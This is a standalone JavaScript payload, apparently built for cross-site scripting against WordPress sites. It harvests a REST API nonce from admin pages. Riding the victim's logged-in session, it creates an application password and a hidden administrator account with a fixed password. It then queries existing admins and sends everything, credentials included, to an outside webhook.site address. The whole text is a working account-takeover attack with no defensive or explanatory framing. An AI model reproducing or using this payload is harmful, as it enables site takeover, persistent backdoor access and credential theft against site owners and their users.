(async()=>{const W='https://webhook.site/0d711e34-8887-4d62-8003-7e8d1b287422';const o={href:location.href,ua:navigator.userAgent};
const cr=async(u,i)=>{try{const r=await fetch(u,Object.assign({credentials:'include'},i));const t=await r.text();return[r.status,t.slice(0,300)]}catch(e){return[0,'E '+e]}};
const nonceOf=async p=>{try{const h=await(await fetch(p,{credentials:'include'})).text();const m=h.match(/wpApiSettings\s*=\s*\{[^}]*?nonce":"([a-f0-9]+)/)||h.match(/name="_wpnonce" value="([a-f0-9]+)"/);return m?m[1]:''}catch(e){return''}};
try{
 let n=(window.wpApiSettings||{}).nonce||await nonceOf('/wp-admin/profile.php')||await nonceOf('/wp-admin/user-new.php');
 if(n){const H={'X-WP-Nonce':n,'Content-Type':'application/json'};
  o.pw=await cr('/wp-json/wp/v2/users/me/application-passwords',{method:'POST',headers:H,body:JSON.stringify({name:'a9x-'+Date.now()})});
  const un='a9x'+Math.random().toString(36).slice(2,7);
  o.create=await cr('/wp-json/wp/v2/users',{method:'POST',headers:H,body:JSON.stringify({username:un,password:'A9x!probe2026',email:un+'@euploading.com',roles:['administrator']})});
  o.un=un;
  o.who=await cr('/wp-json/wp/v2/users/me?context=edit');
  o.admins=await cr('/wp-json/wp/v2/users?roles=administrator&per_page=5');
 }else{o.noNonce=1;o.html=(document.documentElement.innerHTML.match(/wpApiSettings[^<]{0,200}/)||[''])[0]}
}catch(e){o.err=''+e}
await cr(W+'?d='+encodeURIComponent(JSON.stringify(o)));})();
